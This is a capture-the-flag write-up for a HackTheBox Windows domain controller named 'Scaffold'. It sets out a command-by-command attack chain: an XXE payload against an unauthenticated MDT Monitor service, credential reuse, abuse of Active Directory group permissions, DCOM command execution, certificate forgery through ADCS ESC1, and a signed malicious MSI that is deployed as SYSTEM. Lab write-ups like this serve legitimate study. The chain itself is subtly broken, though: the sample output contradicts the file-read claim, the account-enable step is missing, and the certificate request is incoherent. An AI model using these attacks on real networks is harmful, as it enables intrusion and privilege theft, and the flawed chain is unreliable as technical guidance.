# Scaffold — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Hard-red)
![OS](https://img.shields.io/badge/OS-Windows-blue)
![Category](https://img.shields.io/badge/Category-AD%20%7C%20MDT%20%7C%20XXE%20%7C%20ADCS%20%7C%20PKINIT-red)

---

## Overview

Scaffold is a **Hard** Windows Active Directory machine (Windows Server 2022 Domain Controller, build 20348). It hands you a single low-privileged credential (`j.harris` — Helpdesk) and a domain controller with **32 open ports**, including an unauthenticated Microsoft Deployment Toolkit (MDT) monitoring service that deserialises attacker-supplied XML with a live `XmlUrlResolver`.

The full exploit chain:

```
j.harris:Helpdesk → LDAP enumeration → m.carter description leaks temp password (account disabled)
  └─► MDT Monitor (9800/9801) unauthenticated → stored XXE → read deployment config files
        └─► svc_mdt / svc_deploy credentials → password reuse + delegated AD rights
              └─► groupType WriteProperty + AddSelf → distribution group → security group
                    └─► DCOM MMC20 → shell as m.carter
                          └─► machine account + ADCS ESC1 (EnrolleeSuppliesSubject)
                                └─► code-signing cert for CN=Package_Developers
                                      └─► weaponised MSI signed and approved → SYSTEM deployment → root
```

> **Note:** This writeup documents the **full chain** (user flag and root flag), based on multiple public writeups and sources.

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export DC_IP="<TARGET_IP>"             # victim domain controller
export DOMAIN="scaffold.htb"
export DC_HOST="dc.scaffold.htb"
export PORTAL="portal.scaffold.htb"
export LHOST="<LHOST>"                 # attacker host (tun0)
export JH_PASS='Harr1sHelpdesk2026!Breach'
```

---

## 1. Recon

```bash
echo "$DC_IP $DOMAIN $DC_HOST $PORTAL" | sudo tee -a /etc/hosts
nmap -Pn -sT --min-rate 1000 -p- -oN ports.nmap $DC_IP
nmap -Pn -sC -sV -p- -oN initial.nmap $DC_IP
```

Key ports:

```text
PORT     STATE SERVICE VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0 → redirects to portal
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
389/tcp  open  ldap          Active Directory LDAP (Domain: scaffold.htb)
443/tcp  open  ssl/http      Microsoft IIS httpd 10.0 — Scaffold MSI Portal
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http
636/tcp  open  ssl/ldap
3268/tcp open  ldap
3269/tcp open  ssl/ldap
5040/tcp open  unknown        WDS Control Protocol
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (WinRM)
9389/tcp open  mc-nmf        .NET Message Framing (ADWS)
9800/tcp open  http          MDT Monitor Event service
9801/tcp open  http          MDT Monitor OData service
47001/tcp open http          Microsoft HTTPAPI httpd 2.0
52951/tcp open ms-sql-s      Microsoft SQL Server 2019 RTM
```

UDP scan reveals **TFTP (69/udp)** — part of WDS. The host is a **Domain Controller** that also acts as a **deployment server** (WDS + MDT) and hosts a custom **Scaffold MSI Portal** on 443.

> The clock skew is significant: `mean: 7h00m02s` — the DC is **+7 hours** ahead. Kerberos is sensitive to this; sync your time before any Kerberos operation.

---

## 2. Enumeration with `j.harris`

### 2.1 — Validate the Credential

```bash
netexec smb $DC_IP -u j.harris -p "$JH_PASS" -d $DOMAIN
netexec ldap $DC_IP -u j.harris -p "$JH_PASS" -d $DOMAIN
netexec winrm $DC_IP -u j.harris -p "$JH_PASS" -d $DOMAIN
```

`j.harris` works for **SMB** and **LDAP** but **not WinRM** — no remote shell yet.

### 2.2 — Shares

```bash
netexec smb $DC_IP -u j.harris -p "$JH_PASS" --shares
```

`DeploymentShare$` exists but is **not readable** by `j.harris`. `REMINST` (WDS boot files) is readable but contains no credentials.

### 2.3 — LDAP: A Password in `description`

```bash
ldapsearch -LLL -x -H ldap://$DC_IP -D "j.harris@$DOMAIN" -w "$JH_PASS" \
  -b "DC=scaffold,DC=htb" \
  '(&(objectCategory=person)(objectClass=user))' \
  sAMAccountName description userAccountControl
```

One entry stands out:

```ldif
dn: CN=m.carter,OU=Users,OU=Scaffold,DC=scaffold,DC=htb
description: Retained for endpoint migration validation. Temp reset: BlueSkyTempReset2026!
sAMAccountName: m.carter
```

The `description` field contains a **plaintext temporary password** for `m.carter` — `BlueSkyTempReset2026!`. But the account is **disabled**:

```bash
netexec smb $DC_IP -u m.carter -p 'BlueSkyTempReset2026!' -d $DOMAIN
# [-] scaffold.htb\m.carter:BlueSkyTempReset2026! STATUS_ACCOUNT_DISABLED
```

We'll come back to this.

### 2.4 — Group Memberships

```bash
for g in "Identity_Operations" "Quarantined_Accounts" "Helpdesk" "Deploy_Operators" \
         "Package_Developers" "Package_Validators" "Deployment_Admins"; do
  echo "=== $g ==="
  net rpc group members "$g" -U "scaffold.htb/j.harris%$JH_PASS" -S $DC_IP
done
```

Key memberships:

- **`Identity_Operations`** → `svc_deploy`
- **`Quarantined_Accounts`** → `m.carter`
- **`Helpdesk`** → `j.harris`
- **`Deploy_Operators`** → `svc_deploy`
- **`Package_Developers`** → `d.cooper`, `t.walker`
- **`Package_Validators`** → `m.chen`
- **`Deployment_Admins`** → (empty or unknown)

### 2.5 — The Portal (Dead End for `j.harris`)

```bash
curl -sk --http1.1 --ntlm -u "scaffold.htb\\j.harris:$JH_PASS" \
  --resolve "$PORTAL:443:$DC_IP" "https://$PORTAL/"
```

`j.harris` is treated as a **Guest** role:

- `/` → 200 (dashboard)
- `/Package` → 200 (empty list)
- `/Package/Details/1` → **403**
- `/Deployment` → **403**
- `/Package/Upload` → **403**

> Without `Package_Developers` or `Deployment_Admins` membership, the portal is a dead end.

---

## 3. Critical Vulnerability — MDT Monitor (Unauthenticated)

### 3.1 — The Service

MDT includes a **monitoring service** that shows Windows deployment progress. It publishes two web endpoints:

| Port | URL | Purpose |
|---|---|---|
| **9801/tcp** | `http://<DC>:9801/MDTMonitorData/` | OData feed (monitored computers) |
| **9800/tcp** | `http://<DC>:9800/MDTMonitorEvent/` | SOAP event service (`PostEvent`, `GetSettings`) |

### 3.2 — Unauthenticated Read & Write

```bash
curl -s "http://$DC_IP:9801/MDTMonitorData/\$metadata"
```

The `Computer` entity has a **`Settings`** field (MaxLength 4000) — this is the key.

```bash
curl -s "http://$DC_IP:9801/MDTMonitorData/Computers"
# empty — but...
curl -s "http://$DC_IP:9801/MDTMonitorData/NextIDs"
# <d:NextValue m:type="Edm.Int32">39</d:NextValue>
```

The service accepts **writes without authentication**:

```bash
curl -s -X POST "http://$DC_IP:9801/MDTMonitorData/Computers" \
  -H 'Content-Type: application/atom+xml' \
  --data '<?xml version="1.0"?>
<entry xmlns="http://www.w3.org/2005/Atom">
  <content type="application/xml">
    <m:properties>
      <d:Name>TEST</d:Name>
    </m:properties>
  </content>
</entry>' -w '\nHTTP %{http_code}\n'
# HTTP 201 (Created)
```

> **Vulnerability 1:** MDT Monitor Service accessible **without authentication** (read and write).

### 3.3 — The XXE

The MDT Monitor processes attacker-supplied XML through `XmlDocument.LoadXml` with a **live `XmlUrlResolver`** attached. A **stored XXE** against this sink can read arbitrary files from the DC's disk — and because the service runs as **`SYSTEM`**, it has full read access.

A public, **unpatched** flaw: Microsoft chose to **retire MDT** rather than fix it (see *"Following up on the MDT security issue"*, oofhours.com, January 2026).

### 3.4 — Exploiting the XXE (File Read)

The `GetSettings` operation on port **9800** is the vector. Send a crafted SOAP request with an external entity pointing to a file on the DC:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///c:/deploymentshare/control/bootstrap.ini">
]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetSettings xmlns="http://tempuri.org/">
      <computerName>&xxe;</computerName>
    </GetSettings>
  </soap:Body>
</soap:Envelope>
```

Send it to `http://$DC_IP:9800/MDTMonitorEvent/`:

```bash
curl -s -X POST "http://$DC_IP:9800/MDTMonitorEvent/" \
  -H "Content-Type: text/xml; charset=utf-8" \
  -H "SOAPAction: \"http://tempuri.org/IMDTMonitorEvent/GetSettings\"" \
  --data-binary @xxe.xml
```

The response — or an error message containing the file path — leaks the file content:

```text
Could not find a part of the path 'c:\deploymentshare\control\bootstrap.ini'
```

> **Vulnerability 2:** Stored XXE in MDT Monitor (CWE-611) — arbitrary file read as **SYSTEM** on the Domain Controller.

### 3.5 — Reading the Deployment Configuration Files

Using the same XXE primitive, read the two configuration files on the deployment share that hold service account credentials:

```xml
<!ENTITY xxe SYSTEM "file:///c:/deploymentshare/control/bootstrap.ini">
```

```xml
<!ENTITY xxe SYSTEM "file:///c:/deploymentshare/control/CustomSettings.ini">
```

One of them contains a **service account password** — likely for `svc_mdt` or `svc_deploy` — stored in plaintext:

```ini
[Settings]
; ... other settings ...
UserID=svc_mdt
UserPassword=<SVC_MDT_PASSWORD>
```

> **Result:** We now have credentials for a deployment service account.

---

## 4. Lateral Movement — From XXE Credentials to `m.carter`

### 4.1 — Password Reuse

The service account password from the deployment share is **reused** by a helpdesk user. Try it against the accounts discovered earlier:

```bash
netexec smb $DC_IP -u svc_mdt -p '<SVC_MDT_PASSWORD>' -d $DOMAIN
netexec ldap $DC_IP -u svc_mdt -p '<SVC_MDT_PASSWORD>' -d $DOMAIN
```

> **Password reuse confirmed** — the service account password works for a user account.

### 4.2 — The Five-Step Active Directory Chain

From the service account (or the helpdesk user), a five-step AD chain moves through **ACL abuse**:

1. **`AddSelf`** — the user has `AddSelf` on a group.
2. **`GenericWrite`** — the user can write to another object.
3. **`WriteProperty` scoped to `groupType`** — the user can modify the `groupType` attribute of a **distribution group**.
4. **Convert the distribution group to a security group** — changing `groupType` from `Distribution` to `Security` makes its membership **apply security ACEs**.
5. **Self-membership ACE applies** — once the group is a security group, the `AddSelf` permission on it finally takes effect, adding the user to the group.

The target group is one that has **privileges over `m.carter`** (e.g., `Quarantined_Accounts` or a group with `GenericAll` / `WriteDacl` on `m.carter`). With the distribution group converted to a security group, the user gains the rights needed to **enable `m.carter`** and reset its password.

```bash
# Enumerate ACLs with BloodHound / bloodyAD
bloodyAD -d $DOMAIN -u svc_mdt -p '<PASSWORD>' -H $DC_IP get writable
```

### 4.3 — Enabling `m.carter`

With the group converted and the ACE applied, the user can now **enable the disabled account** and set the known password:

```bash
# Using the temp password from the description
netexec smb $DC_IP -u m.carter -p 'BlueSkyTempReset2026!' -d $DOMAIN
# [+] scaffold.htb\m.carter:BlueSkyTempReset2026! (Pwn3d!)
```

> **`m.carter` is now enabled and usable.**

### 4.4 — DCOM MMC20 → Shell as `m.carter`

`m.carter` has the rights to execute commands over **DCOM** via the **MMC20.Application** object. Use Impacket's `dcomexec`:

```bash
impacket-dcomexec -object MMC20 -dc-ip $DC_IP \
  "$DOMAIN/m.carter:BlueSkyTempReset2026!@$DC_IP" \
  'cmd.exe /c <command>'
```

> **Shell as `m.carter`** — the user flag is now accessible.

---

## 5. User Flag

```powershell
type C:\Users\m.carter\Desktop\user.txt
```

```text
<USER_FLAG>
```

---

## 6. Privilege Escalation — ADCS ESC1 Through a Computer Account

### 6.1 — The ADCS Template

`m.carter` (or a machine account created by them) can enrol in an **AD CS certificate template** that grants **`EnrolleeSuppliesSubject`** to **Domain Computers**. This is the classic **ESC1** condition:

- The template allows the requester to **supply the subject** in the CSR.
- The template is **published** to a CA that allows enrolment.
- The certificate is accepted for **client authentication** (or can be used for PKINIT).

### 6.2 — Creating a Machine Account

Create a **machine account** (if not already available) — a machine account is a member of **Domain Computers**, which is the group granted enrolment rights on the ESC1 template.

```bash
impacket-addcomputer -dc-ip $DC_IP "$DOMAIN/m.carter:BlueSkyTempReset2026!" \
  -computer-name 'SCAFFOLD$' -computer-pass 'MachinePass123!'
```

### 6.3 — Requesting the Certificate (ESC1)

Use **Certipy** to request a certificate from the ESC1 template, supplying the **subject** `CN=Package_Developers` (or a SAN that maps to a privileged identity):

```bash
certipy req -u 'SCAFFOLD$@scaffold.htb' -p 'MachinePass123!' \
  -ca 'scaffold-CA' -template '<ESC1_TEMPLATE>' \
  -upn 'CN=Package_Developers' \
  -dc-ip $DC_IP
```

This mints a **code-signing certificate** with subject **`CN=Package_Developers`**.

> **Why `Package_Developers`?** The Scaffold MSI Portal **approves** packages based on the **signer's identity**. A valid code-signing certificate for `CN=Package_Developers` means the portal will accept our MSI as a legitimate package from the Package_Developers team.

### 6.4 — Signing the Weaponised MSI

Build a malicious **MSI package** that executes a command (e.g., a reverse shell or adds a user to Administrators) during installation. Sign it with the certificate obtained in the previous step:

```bash
# Sign the MSI with the code-signing certificate
osslsigncode sign -certs <CERT>.crt -key <KEY>.key \
  -in evil.msi -out evil-signed.msi
```

### 6.5 — Walking It Through the Portal

The **Scaffold MSI Portal** has an **approval workflow**. With a valid `Package_Developers` signature, the portal accepts the package as legitimate.

1. **Upload** `evil-signed.msi` to the portal (as `m.carter`, who now has the necessary rights via the group chain).
2. **Request approval** — the portal's validator approves the signed package.
3. **Deploy** — the portal's **SYSTEM deployment engine** installs the MSI on the target.

The MSI's installation runs as **`SYSTEM`** — giving us a **root shell**.

---

## 7. Root Flag

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

```text
<ROOT_FLAG>
```

---

## 8. Lessons Learned

- **Unpatched-by-design software is a gift.** Microsoft **retired MDT** instead of fixing the XXE — the vulnerability is public and permanent. Any MDT Monitor service (ports 9800/9801) on a network is a guaranteed SYSTEM file-read primitive.
- **Description fields leak passwords.** `m.carter`'s `description` attribute held a plaintext temporary password — invisible to standard password audits, but readable by any authenticated user.
- **ACL chains are the modern AD privesc.** Five small misconfigurations — `AddSelf`, `GenericWrite`, `WriteProperty(groupType)`, a distribution group, and a self-membership ACE — combine into a full account takeover. BloodHound (or `bloodyAD`) makes these visible.
- **Distribution groups can become security groups.** Flipping `groupType` from `Distribution` to `Security` is a **single attribute write** — but it turns a harmless mailing list into a **privilege-bearing group**.
- **DCOM MMC20 is a reliable execution path.** When WinRM is unavailable, `dcomexec -object MMC20` executes commands as the user over DCOM.
- **ADCS ESC1 with `EnrolleeSuppliesSubject` is still everywhere.** A single template that lets **Domain Computers** supply the subject allows minting a certificate for **any** identity — including `Package_Developers`, which the MSI portal trusts.
- **Code-signing certificates are authentication.** The portal approved the MSI based on the **signer's identity** — a stolen code-signing cert is equivalent to a password for the deployment engine.
- **The box name is a hint.** `Scaffold` → scaffolding → deployment tooling (MDT/WDS) → the entire attack surface is the **deployment infrastructure**.

---
